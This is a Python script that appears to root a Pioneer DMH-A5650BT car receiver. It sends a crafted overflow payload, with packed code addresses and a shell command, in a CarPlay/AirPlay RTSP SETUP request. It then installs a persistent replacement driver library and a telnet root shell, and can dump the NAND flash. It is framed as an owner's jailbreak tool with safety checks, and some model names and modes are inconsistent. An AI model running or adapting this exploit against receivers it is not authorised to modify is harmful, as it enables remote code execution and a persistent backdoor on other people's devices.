#!/usr/bin/env python3
"""Interactive, fresh-stock DMH-A5650BT PIO_WS02_1.0.0[78] boot-root installer.

Linux host requirements: Python 3.10+, cryptography, ip, iw, findmnt,
lsblk and openssl. Run `python3 install.py --help` for arguments.
The USB stays in the host for staging, then moves to the receiver.
"""

import argparse
import base64
import getpass
import hashlib
import ipaddress
import json
import os
import plistlib
import re
import secrets
import shlex
import socket
import struct
import subprocess
import tarfile
import time
from datetime import datetime, timezone
from pathlib import Path

from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey, X25519PublicKey
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat

HERE = Path(__file__).resolve().parent
PROOF_SHA = "cdbdaca5c3fd8760e0a7fd6e6198cbf336fec53add72cab63d951c93f6643b27"
BUNDLE_SHA = "a9b85b6d8e2f164069f6ef66bdbb1908f1179f2122b00dbb9fff6ede2debcc45"
WRAPPER_SHA = "ab3ed5258a726222645e59131293caab180b881ac886446fd5d13a36cbeded76"
STOCK_SHA = "34678da8710493c9d6f9b57e3aac2f72cc768339a1557bae51e67adcabd6bd47"
SERVER = "AirTunes/450.14.2"
REQUEST = b"OPTIONS * RTSP/1.0\r\nCSeq: 1\r\nContent-Length: 0\r\n\r\n"
COMMAND = b'for d in /media/sd*; do sh "$d/proof.sh" "$d"; done\0'
assert len(COMMAND) == 52
MEMBERS = {"wrapper.so", "wrapper.c", "install_persistence.sh", "auth_tcp.sh",
           "telnet_compat.sh", "start_root_console.sh", "restore_stock.sh",
           "dump_on_receiver.sh"}
STATE_DIR = Path.home() / ".local/state/pioneer-boot-root-installer"


def sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def check_package() -> dict[str, bytes]:
    proof = (HERE / "proof.sh").read_bytes()
    archive = (HERE / "persistence.tar.gz").read_bytes()
    if sha(proof) != PROOF_SHA or sha(archive) != BUNDLE_SHA:
        raise ValueError("package checksum mismatch")
    with tarfile.open(HERE / "persistence.tar.gz", "r:gz") as tar:
        names = set(tar.getnames())
        if names != MEMBERS or any(not m.isfile() for m in tar.getmembers()):
            raise ValueError("unexpected persistence archive members")
        files = {name: tar.extractfile(name).read() for name in MEMBERS}
    if sha(files["wrapper.so"]) != WRAPPER_SHA or len(files["wrapper.so"]) != 1120764:
        raise ValueError("wrapper checksum or size mismatch")
    return {"proof.sh": proof, **files}


def validate_usb(root: Path) -> None:
    if not root.is_dir() or root == Path("/"):
        raise ValueError("--usb must name the mounted FAT32 USB root")
    data = json.loads(subprocess.check_output(["findmnt", "-J", "--target", str(root)], text=True))
    mounts = data.get("filesystems", [])
    if len(mounts) != 1 or Path(mounts[0]["target"]).resolve() != root:
        raise ValueError("--usb must be the root of its mount")
    mount = mounts[0]
    if mount.get("fstype") != "vfat" or not mount.get("source", "").startswith("/dev/"):
        raise ValueError("--usb must be a block-backed FAT32/vfat filesystem")
    transport = subprocess.check_output(["lsblk", "-s", "-n", "-o", "TRAN", mount["source"]], text=True)
    if "usb" not in transport.split():
        raise ValueError("--usb block device is not USB transport")
    proof = root / "proof.sh"
    if proof.exists() and sha(proof.read_bytes()) != PROOF_SHA:
        raise ValueError("pre-existing USB proof.sh has different bytes")
    for name in ("PIONEER_ROOT_HASH", "PIONEER_INSTALL_REQUEST",
                 "PIONEER_INSTALL_RESULT.txt", "PIONEER_STOCK_DRIVER_BACKUP.so",
                 ".PIONEER_BOOT_ROOT"):
        if (root / name).exists():
            raise ValueError(f"staging path already exists: {name}")


def password_hash(password: str) -> str:
    salt = secrets.token_hex(8)
    result = subprocess.run(["openssl", "passwd", "-6", "-salt", salt, "-stdin"],
                            input=password + "\n", text=True, capture_output=True, check=True)
    value = result.stdout.strip()
    if not value.startswith("$6$" + salt + "$"):
        raise ValueError("unexpected password-hash format")
    return value


def write_file(path: Path, data: bytes) -> None:
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
    with os.fdopen(fd, "wb") as file:
        file.write(data)


def stage(root: Path, files: dict[str, bytes], digest: str) -> None:
    created = []
    try:
        if not (root / "proof.sh").exists():
            write_file(root / "proof.sh", files["proof.sh"])
            created.append(root / "proof.sh")
        for name, value in (("PIONEER_ROOT_HASH", (digest + "\n").encode()),
                            ("PIONEER_INSTALL_REQUEST", b"owner boot-root install\n")):
            path = root / name
            write_file(path, value)
            created.append(path)
        folder = root / ".PIONEER_BOOT_ROOT"
        folder.mkdir(mode=0o700)
        created.append(folder)
        for name in sorted(MEMBERS):
            path = folder / name
            write_file(path, files[name])
            created.append(path)
        os.sync()
    except BaseException:
        for path in reversed(created):
            if path.is_dir():
                path.rmdir()
            else:
                path.unlink(missing_ok=True)
        raise


def check_target(host: str, interface: str) -> str:
    address = ipaddress.ip_address(host)
    if not isinstance(address, ipaddress.IPv4Address) or not address.is_private:
        raise ValueError("target must be a private IPv4 address")
    link = subprocess.check_output(["iw", "dev", interface, "link"], text=True)
    ssid = next((line.strip()[6:] for line in link.splitlines()
                 if line.strip().startswith("SSID: ")), "")
    if not ssid.startswith("DMH-A5650BT"):
        raise ValueError("interface is not joined to a DMH-A5450BT hotspot")
    routes = json.loads(subprocess.check_output(["ip", "-j", "route", "get", host], text=True))
    route = routes[0] if routes else {}
    if route.get("dev") != interface or route.get("gateway"):
        raise ValueError("target route does not go directly through the selected interface")
    return ssid


def wait_target(host: str, interface: str, seconds: float) -> str:
    end = time.monotonic() + seconds
    last = None
    while time.monotonic() < end:
        try:
            return check_target(host, interface)
        except (OSError, ValueError, subprocess.CalledProcessError) as exc:
            last = exc
            time.sleep(1)
    raise TimeoutError(f"receiver hotspot route did not return: {last}")


def read_response(sock: socket.socket, timeout: float) -> tuple[int, dict[str, str], bytes]:
    deadline = time.monotonic() + timeout
    data = bytearray()
    while b"\r\n\r\n" not in data:
        sock.settimeout(max(0.01, deadline - time.monotonic()))
        part = sock.recv(min(1024, 4100 - len(data)))
        if not part or len(data) + len(part) > 4100:
            raise ValueError("short or oversized RTSP header")
        data.extend(part)
    head, body = bytes(data).split(b"\r\n\r\n", 1)
    lines = head.split(b"\r\n")
    parts = lines[0].split()
    if len(parts) < 2 or parts[0] != b"RTSP/1.0" or not parts[1].isdigit():
        raise ValueError("invalid RTSP status")
    fields = {}
    for line in lines[1:]:
        key, sep, value = line.partition(b":")
        if not sep:
            raise ValueError("invalid RTSP header")
        fields[key.decode("ascii").lower()] = value.strip().decode("ascii", "replace")
    length_text = fields.get("content-length", "0")
    if not length_text.isdigit() or int(length_text) > 8192:
        raise ValueError("invalid RTSP body length")
    length = int(length_text)
    if len(body) > length:
        raise ValueError("unexpected RTSP trailing bytes")
    while len(body) < length:
        sock.settimeout(max(0.01, deadline - time.monotonic()))
        part = sock.recv(length - len(body))
        if not part:
            raise ValueError("short RTSP body")
        body += part
    return int(parts[1]), fields, body


def exchange(sock: socket.socket, method: str, path: str, seq: int,
             body: bytes, mime: str, timeout: float) -> tuple[int, dict[str, str], bytes]:
    request = (f"{method} {path} RTSP/1.0\r\nCSeq: {seq}\r\n"
               f"Content-Type: {mime}\r\nContent-Length: {len(body)}\r\n\r\n").encode() + body
    if len(request) > 1024:
        raise ValueError("RTSP request too large")
    sock.sendall(request)
    status, fields, reply = read_response(sock, timeout)
    if fields.get("cseq") != str(seq):
        raise ValueError("unexpected RTSP sequence")
    return status, fields, reply


def encrypted_key(private: X25519PrivateKey, auth: bytes, plain: bytes) -> bytes:
    if len(auth) < 40:
        raise ValueError("short auth response")
    cert_len = struct.unpack_from(">I", auth, 32)[0]
    cursor = 36 + cert_len
    if cursor + 4 > len(auth):
        raise ValueError("short auth certificate")
    sig_len = struct.unpack_from(">I", auth, cursor)[0]
    cursor += 4
    if cursor + sig_len != len(auth):
        raise ValueError("invalid auth signature")
    secret = private.exchange(X25519PublicKey.from_public_bytes(auth[:32]))
    key = hashlib.sha1(b"AES-KEY" + secret).digest()[:16]
    iv = hashlib.sha1(b"AES-IV" + secret).digest()[:16]
    cipher = Cipher(algorithms.AES(key), modes.CTR(iv)).encryptor()
    cipher.update(auth[cursor:])
    return cipher.update(plain)


def auth(sock: socket.socket, timeout: float) -> tuple[X25519PrivateKey, bytes]:
    private = X25519PrivateKey.generate()
    public = private.public_key().public_bytes(Encoding.Raw, PublicFormat.Raw)
    status, _, reply = exchange(sock, "POST", "/auth-setup", 1,
                                b"\x01" + public, "application/octet-stream", timeout)
    if status != 200:
        raise ValueError("AirPlay authentication failed")
    return private, reply


def setup_body(name: str, encrypted: bytes) -> bytes:
    return plistlib.dumps({"name": name, "et": 16, "ekey": encrypted,
                           "eiv": b"\0" * 16}, fmt=plistlib.FMT_BINARY)


def exploit_plaintext() -> bytes:
    plain = bytearray(b"K" * 384)
    struct.pack_into("<I", plain, 188, 0x33aa4)
    struct.pack_into("<I", plain, 192, 0x33d08)
    struct.pack_into("<I", plain, 196, 0x4a723)
    plain[212:212 + len(COMMAND)] = COMMAND
    return bytes(plain)


def one_shot(host: str, interface: str, timeout: float) -> None:
    ssid = check_target(host, interface)
    with socket.create_connection((host, 7000), timeout) as sock:
        sock.sendall(REQUEST)
        status, fields, _ = read_response(sock, timeout)
    if status != 200 or fields.get("server") != SERVER or fields.get("cseq") != "1":
        raise ValueError("CarPlay OPTIONS identity mismatch")
    if check_target(host, interface) != ssid:
        raise ValueError("hotspot changed before preflight")
    with socket.create_connection((host, 7000), timeout) as sock:
        private, reply = auth(sock, timeout)
        key = encrypted_key(private, reply, b"K" * 16)
        status, _, _ = exchange(sock, "SETUP", "rtsp://0.0.0.0", 2,
                                setup_body("ONE_SHOT_PREFLIGHT", key),
                                "application/x-apple-binary-plist", timeout)
    if status != 200:
        raise ValueError("normal 16-byte SETUP failed")
    if check_target(host, interface) != ssid:
        raise ValueError("hotspot changed before entry")
    with socket.create_connection((host, 7000), timeout) as sock:
        private, reply = auth(sock, timeout)
        body = setup_body("ONE_SHOT_USB_STAGE", encrypted_key(private, reply, exploit_plaintext()))
        request = (b"SETUP rtsp://0.0.0.0 RTSP/1.0\r\nCSeq: 2\r\n"
                   b"Content-Type: application/x-apple-binary-plist\r\nContent-Length: "
                   + str(len(body)).encode() + b"\r\n\r\n" + body)
        if len(request) > 1024:
            raise ValueError("entry request too large")
        sock.sendall(request)  # Exactly one malformed SETUP; no retry.
        try:
            read_response(sock, timeout)
        except (OSError, TimeoutError, ValueError):
            pass


def console(host: str, port: int, password: str, timeout: float = 5) -> socket.socket:
    sock = socket.create_connection((host, port), timeout)
    sock.settimeout(timeout)
    if b"Password:" not in sock.recv(512):
        raise ValueError(f"port {port} has no password prompt")
    sock.sendall((password + "\n").encode())
    data = bytearray()
    while b"Authenticated" not in data:
        part = sock.recv(4096)
        if not part or len(data) > 8192:
            raise ValueError("password not accepted")
        data.extend(part)
    marker = b"__ROOT_UID_CHECK__"
    sock.sendall(b"/bin/busybox id; echo " + marker + b"\n")
    check = bytearray()
    while marker not in check.splitlines():
        part = sock.recv(4096)
        if not part or len(check) > 8192:
            raise ValueError("could not verify root UID")
        check.extend(part)
    if b"uid=0(root)" not in check:
        raise ValueError("authenticated console is not root")
    return sock


def command(sock: socket.socket, shell: str, limit: int = 200000) -> str:
    marker = "__PIONEER_INSTALL_END_" + secrets.token_hex(8) + "__"
    sock.sendall(shell.encode() + b"; echo; echo " + marker.encode() + b"\n")
    data = bytearray()
    while marker.encode() not in data.splitlines():
        part = sock.recv(4096)
        if not part or len(data) + len(part) > limit:
            raise ValueError("receiver command ended early or exceeded output limit")
        data.extend(part)
    return data.decode("utf-8", "replace")


def wait_console(host: str, port: int, password: str, deadline: float) -> socket.socket:
    until = time.monotonic() + deadline
    while time.monotonic() < until:
        try:
            return console(host, port, password)
        except (OSError, ValueError):
            time.sleep(1)
    raise TimeoutError(f"root console on port {port} did not appear")


def save_result(result: dict) -> Path:
    STATE_DIR.mkdir(mode=0o700, parents=True, exist_ok=True)
    path = STATE_DIR / ("install-" + datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ") + ".json")
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
    with os.fdopen(fd, "w") as file:
        json.dump(result, file, indent=2)
        file.write("\n")
    return path


def dump_receiver(host: str, interface: str, files: dict[str, bytes]) -> None:
    """Launch the already proven logical/OOB nanddump pattern over boot root."""
    ssid = wait_target(host, interface, 30)
    password = getpass.getpass("Root console password: ")
    sock = console(host, 23, password, timeout=8)
    def live(shell: str) -> str:
        nonlocal sock
        try:
            return command(sock, shell)
        except (OSError, ValueError):
            sock.close()
            print("Console connection dropped; reconnecting while the receiver dump continues.", flush=True)
            sock = wait_console(host, 23, password, 20)
            return command(sock, shell)
    try:
        roots = command(sock, "for d in /media/sd*; do [ -d \"$d\" ] && echo USBROOT_$d; done")
        paths = sorted(set(re.findall(r"USBROOT_(/media/sd[a-z][0-9]+)", roots)))
        if len(paths) != 1:
            raise ValueError("insert exactly one FAT32 USB stick into the receiver")
        usbdir = paths[0]
        stage = "/tmp/pioneer_dump_on_receiver"
        encoded = base64.b64encode(files["dump_on_receiver.sh"]).decode("ascii")
        for offset in range(0, len(encoded), 512):
            part = encoded[offset:offset + 512]
            mode = ">" if offset == 0 else ">>"
            command(sock, f"printf '%s' '{part}' {mode} {stage}.b64")
        decoded = command(sock, f"/bin/busybox base64 -d {stage}.b64 > {stage}.sh && /bin/busybox sha256sum {stage}.sh")
        expected = sha(files["dump_on_receiver.sh"])
        if expected not in decoded:
            raise ValueError("receiver-side dump script did not transfer exactly")
        started = command(sock, f"/bin/busybox nohup /bin/busybox setsid /bin/sh {stage}.sh {shlex.quote(usbdir)} </dev/null >/tmp/pioneer-dump-launch.log 2>&1 & echo DUMP_PID_$!")
        if "DUMP_PID_" not in started:
            raise ValueError("dump process did not launch")
        print(f"Dump started on {ssid}, writing {usbdir}/DMH_A5450BT_DUMP. Leave the USB and receiver powered on.", flush=True)
        root = usbdir + "/DMH_A5450BT_DUMP"
        deadline = time.monotonic() + 1200
        while time.monotonic() < deadline:
            time.sleep(10)
            status = live(f"if [ -f {root}/DONE ]; then echo DUMP_COMPLETE; elif [ -f {root}/PARTIAL ]; then echo DUMP_PARTIAL; elif [ ! -f {root}/run.log ] && [ -s /tmp/pioneer-dump-launch.log ]; then /bin/busybox cat /tmp/pioneer-dump-launch.log; echo DUMP_LAUNCH_FAILED; else /bin/busybox tail -n 2 {root}/run.log 2>/dev/null; fi")
            if "DUMP_COMPLETE" in status:
                count = live(f"/bin/busybox wc -l {root}/logical-sha256.txt {root}/with_oob-sha256.txt; /bin/busybox du -sh {root}")
                if "50 total" not in count:
                    raise ValueError("dump marked complete but manifests have wrong line count")
                live(f"/bin/busybox rm -f {stage}.b64 {stage}.sh")
                print("Receiver dump complete. Move the USB back to the computer, then run --verify-dump --usb MOUNT_PATH.")
                return
            if "DUMP_PARTIAL" in status:
                raise ValueError("receiver reported a partial dump; inspect its run.log before removing USB")
            if "DUMP_LAUNCH_FAILED" in status:
                raise ValueError("receiver dump failed preflight: " + status[-600:])
            progress = [line for line in status.splitlines() if line.startswith(("BEGIN ", "END ", "PASS_"))]
            if progress:
                print(progress[-1], flush=True)
        raise TimeoutError("dump exceeded 20 minutes; it may still be running on the receiver")
    finally:
        del password
        try:
            sock.sendall(b"exit\n")
        except OSError:
            pass
        sock.close()


def verify_dump(usb: Path) -> None:
    """Independently hash all 50 files after moving the USB back to Linux."""
    root = usb.resolve(strict=True)
    data = json.loads(subprocess.check_output(["findmnt", "-J", "--target", str(root)], text=True))
    mount = data["filesystems"][0]
    if Path(mount["target"]).resolve() != root or mount.get("fstype") != "vfat":
        raise ValueError("--usb must be the mounted FAT32 USB root")
    dump = root / "DMH_A5450BT_DUMP"
    result = verify_dump_directory(dump)
    path = save_result({"dump_verification": result})
    print(f"VERIFIED_ALL 50 files, {result['total_bytes']} bytes. Record: {path}")


def verify_dump_directory(dump: Path) -> dict:
    """Hash and size-check an already acquired directory (no device access)."""
    if (dump / "DONE").read_text().strip() != "DUMP_COMPLETE":
        raise ValueError("receiver completion marker missing")
    parts = {int(n): int(size, 16) for n, size in re.findall(
        r'mtd(\d+):\s+([0-9a-f]+)\s+[0-9a-f]+\s+"[^"]+"',
        (dump / "proc_mtd.txt").read_text())}
    if set(parts) != set(range(25)):
        raise ValueError("partition table differs from 25-partition target")
    result = {"verified_utc": datetime.now(timezone.utc).isoformat(),
              "source": str(dump), "files": [], "total_bytes": 0}
    for kind in ("logical", "with_oob"):
        hashes = {}
        sizes = {}
        for line in (dump / f"{kind}-sha256.txt").read_text().splitlines():
            digest, name = line.split(maxsplit=1)
            match = re.fullmatch(r"mtd(\d+)\.bin", Path(name).name)
            if not match or not re.fullmatch(r"[0-9a-f]{64}", digest):
                raise ValueError("bad dump hash manifest")
            n = int(match.group(1))
            if n in hashes:
                raise ValueError("duplicate dump hash entry")
            hashes[n] = digest
        for line in (dump / f"{kind}-sizes.txt").read_text().splitlines():
            size, name = line.split(maxsplit=1)
            match = re.fullmatch(r"mtd(\d+)\.bin", Path(name).name)
            if not match or not size.isdigit():
                raise ValueError("bad dump size manifest")
            n = int(match.group(1))
            if n in sizes:
                raise ValueError("duplicate dump size entry")
            sizes[n] = int(size)
        if set(hashes) != set(range(25)) or set(sizes) != set(range(25)):
            raise ValueError(f"incomplete {kind} manifest")
        for n in range(25):
            expected_size = parts[n] if kind == "logical" else parts[n] * 17 // 16
            path = dump / kind / f"mtd{n}.bin"
            if sizes[n] != expected_size or path.stat().st_size != expected_size:
                raise ValueError(f"{kind} mtd{n} size mismatch")
            digest = hashlib.sha256()
            with path.open("rb") as source:
                while block := source.read(1024 * 1024):
                    digest.update(block)
            if digest.hexdigest() != hashes[n]:
                raise ValueError(f"{kind} mtd{n} hash mismatch")
            result["files"].append({"pass": kind, "mtd": n,
                                    "bytes": expected_size, "sha256": hashes[n]})
            result["total_bytes"] += expected_size
            print(f"VERIFIED {kind} mtd{n}", flush=True)
    return result


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--usb", type=Path, help="mounted FAT32 USB root on this Linux host")
    parser.add_argument("--interface", help="Wi-Fi interface used for receiver hotspot")
    parser.add_argument("--host", default="192.168.0.1")
    parser.add_argument("--parked", action="store_true", help="confirm a parked vehicle or bench receiver")
    parser.add_argument("--self-check", action="store_true", help="validate package files only")
    parser.add_argument("--experimental-offline-profile", action="store_true", help="acknowledge that this model has QEMU proof only")
    parser.add_argument("--dump", action="store_true", help="after root, dump all NAND partitions to a receiver-attached FAT32 USB")
    parser.add_argument("--verify-dump", action="store_true", help="verify all 50 dump files after moving USB back to Linux")
    parser.add_argument("--prepare-reusable", action="store_true", help="stage one USB for repeated same-build installations")
    parser.add_argument("--skip-usb", action="store_true", help="install using an already staged USB in the receiver")
    args = parser.parse_args()
    files = check_package()
    if args.self_check:
        print("PACKAGE_OK: proof, persistence archive and wrapper checksums match")
        return
    if not args.experimental_offline_profile:
        parser.error("DMH-A5650BT is an offline-proven experimental profile; pass --experimental-offline-profile")
    if args.dump and args.verify_dump:
        parser.error("choose --dump or --verify-dump")
    if args.verify_dump:
        parser.error("NAND verification mode is not validated for this experimental model")
        if not args.usb:
            parser.error("--verify-dump requires --usb MOUNT_PATH")
        verify_dump(args.usb)
        return
    if args.dump:
        parser.error("NAND dump mode is not validated for this experimental model")
        if not args.interface or not args.parked or args.host != "192.168.0.1":
            parser.error("--dump requires --interface, --parked and host 192.168.0.1")
        dump_receiver(args.host, args.interface, files)
        return
    if args.prepare_reusable and args.skip_usb:
        parser.error("choose --prepare-reusable or --skip-usb")
    if args.prepare_reusable:
        if not args.usb:
            parser.error("--prepare-reusable requires --usb MOUNT_PATH")
        root = args.usb.resolve(strict=True)
        validate_usb(root)
        password = getpass.getpass("Choose reusable USB/root password: ")
        if len(password) < 12 or any(ord(char) < 33 or ord(char) > 126 for char in password):
            parser.error("password must contain at least 12 printable ASCII characters without spaces")
        if getpass.getpass("Repeat password: ") != password:
            parser.error("passwords did not match")
        digest = password_hash(password)
        stage(root, files, digest)
        del digest, password
        print("REUSABLE_USB_READY: safely eject it. For each fresh same-build unit, insert it in the receiver and run --skip-usb on Neo.")
        return
    if args.skip_usb:
        if args.usb or not args.interface or not args.parked:
            parser.error("--skip-usb needs --interface and --parked, with no --usb")
    elif not args.usb or not args.interface or not args.parked:
        parser.error("--usb, --interface and --parked are required for installation")
    if args.host != "192.168.0.1":
        parser.error("this verified USB stage binds only to 192.168.0.1")
    if args.skip_usb:
        password = getpass.getpass("Reusable USB/root password: ")
        result = {"host": args.host, "interface": args.interface, "phase": "reusable_usb_in_receiver"}
    else:
        root = args.usb.resolve(strict=True)
        validate_usb(root)
        password = getpass.getpass("Choose root console password: ")
        if len(password) < 12 or any(ord(char) < 33 or ord(char) > 126 for char in password):
            parser.error("password must contain at least 12 printable ASCII characters without spaces")
        if getpass.getpass("Repeat password: ") != password:
            parser.error("passwords did not match")
        digest = password_hash(password)
        stage(root, files, digest)
        del digest
        print("USB staged. Safely eject it, insert it into the Pioneer, join its Wi-Fi hotspot, then press Enter.")
        input()
        result = {"host": args.host, "interface": args.interface, "phase": "staged"}
    try:
        result["ssid"] = wait_target(args.host, args.interface, 30)
        one_shot(args.host, args.interface, 5)
        print("CarPlay entry sent once; waiting for temporary authenticated root console.")
        sock = wait_console(args.host, 2323, password, 25)
        try:
            found = command(sock, "for d in /media/sd*; do if [ -f \"$d/PIONEER_INSTALL_REQUEST\" ]; then echo USBROOT_$d; fi; done")
            roots = sorted(set(re.findall(r"USBROOT_(/media/sd[a-z][0-9]+)", found)))
            if len(roots) != 1:
                raise ValueError("expected exactly one staged USB root")
            usbdir = roots[0]
            proof = command(sock, f"cat {shlex.quote(usbdir)}/PIONEER_INSTALL_RESULT.txt; id")
            if "phase=ready" not in proof or "uid=0(root)" not in proof:
                raise ValueError("first-run root proof failed")
            result["phase"] = "temporary_root_verified"
            if args.skip_usb:
                current = command(sock, "/bin/busybox sha256sum /media/flash/nvm/goc/libGbtsDriver.so")
                if STOCK_SHA not in current:
                    raise ValueError("target is not the verified fresh stock NVM driver")
                archive = command(sock, f"if [ -f {shlex.quote(usbdir)}/PIONEER_STOCK_DRIVER_BACKUP.so ]; then h=$(/bin/busybox sha256sum {shlex.quote(usbdir)}/PIONEER_STOCK_DRIVER_BACKUP.so); set -- $h; [ \"$1\" = {STOCK_SHA} ] || exit 41; /bin/busybox mkdir -p {shlex.quote(usbdir)}/PIONEER_PRIOR_BACKUPS; n=1; while [ -e {shlex.quote(usbdir)}/PIONEER_PRIOR_BACKUPS/backup-$n.so ]; do n=$((n+1)); done; /bin/busybox mv {shlex.quote(usbdir)}/PIONEER_STOCK_DRIVER_BACKUP.so {shlex.quote(usbdir)}/PIONEER_PRIOR_BACKUPS/backup-$n.so && echo PRIOR_BACKUP_ARCHIVED_$n; fi")
                if "PIONEER_STOCK_DRIVER_BACKUP.so" in archive and "PRIOR_BACKUP_ARCHIVED_" not in archive:
                    raise ValueError("could not archive prior stock-driver backup")
            install = command(sock, f"/bin/sh {shlex.quote(usbdir)}/.PIONEER_BOOT_ROOT/install_persistence.sh {shlex.quote(usbdir)} --execute", 300000)
            if "PERSISTENCE_INSTALLED" not in install:
                raise ValueError("persistent installer failed: " + install[-1200:])
            result["phase"] = "nvm_installed"
        finally:
            sock.close()
        print("NVM installed and stock driver backed up. Cut receiver power fully for 20 seconds, power it on with the USB still inserted, reconnect this computer to the same hotspot, then press Enter.")
        input()
        if wait_target(args.host, args.interface, 60) != result["ssid"]:
            raise ValueError("post-boot hotspot identity changed")
        sock = wait_console(args.host, 23, password, 60)
        try:
            audit = command(sock, "id; /bin/busybox sha256sum /media/flash/nvm/goc/libGbtsDriver.so /media/flash/nvm/goc/libGbtsDriver.stock.so; /bin/busybox cat /media/flash/nvm/goc/OWNER_PERSISTENT_BOOT_LOG.txt; /bin/busybox ps | /bin/busybox grep -E 'gocsdk|bluetooth_server' | /bin/busybox grep -v grep")
            if "uid=0(root)" not in audit or WRAPPER_SHA not in audit or STOCK_SHA not in audit or "persistent_boot=1" not in audit or "gocsdk" not in audit or "bluetooth_server" not in audit:
                raise ValueError("cold-boot root verification failed")
            result["phase"] = "cold_boot_root_verified"
            result["usb_stock_backup"] = usbdir + "/PIONEER_STOCK_DRIVER_BACKUP.so"
            if args.skip_usb:
                result["reusable_stage_retained"] = True
            else:
                cleanup = command(sock, f"[ -f {shlex.quote(usbdir)}/PIONEER_ROOT_HASH ] && /bin/busybox rm -f {shlex.quote(usbdir)}/PIONEER_ROOT_HASH {shlex.quote(usbdir)}/PIONEER_INSTALL_REQUEST {shlex.quote(usbdir)}/PIONEER_INSTALL_RESULT.txt {shlex.quote(usbdir)}/proof.sh && [ ! -e {shlex.quote(usbdir)}/PIONEER_ROOT_HASH ] && echo TEMP_STAGE_CLEARED")
                result["temp_stage_cleared"] = "TEMP_STAGE_CLEARED" in cleanup
        finally:
            sock.close()
        print("SUCCESS: cold-boot root verified on 192.168.0.1:23. No cleartext password was written to USB or receiver storage.")
        if args.skip_usb:
            print("Reusable USB stage retained for the next same-build unit; the chosen password is shared across these installations.")
        elif result["temp_stage_cleared"]:
            print("The temporary USB password hash and first-run stage were removed.")
        else:
            print("The USB stage was not cleared; remove PIONEER_ROOT_HASH from the USB after checking its mount.")
        print("Keep your chosen password and the USB stock-driver backup safe. Use a Telnet client to connect to 192.168.0.1 port 23.")
    except BaseException as exc:
        result["error"] = f"{type(exc).__name__}: {exc}"
        print("Installer stopped:", result["error"])
        print("The USB stock-driver backup and NVM stock companion, if created, were not removed.")
        raise
    finally:
        del password
        print("Local result:", save_result(result))


if __name__ == "__main__":
    main()
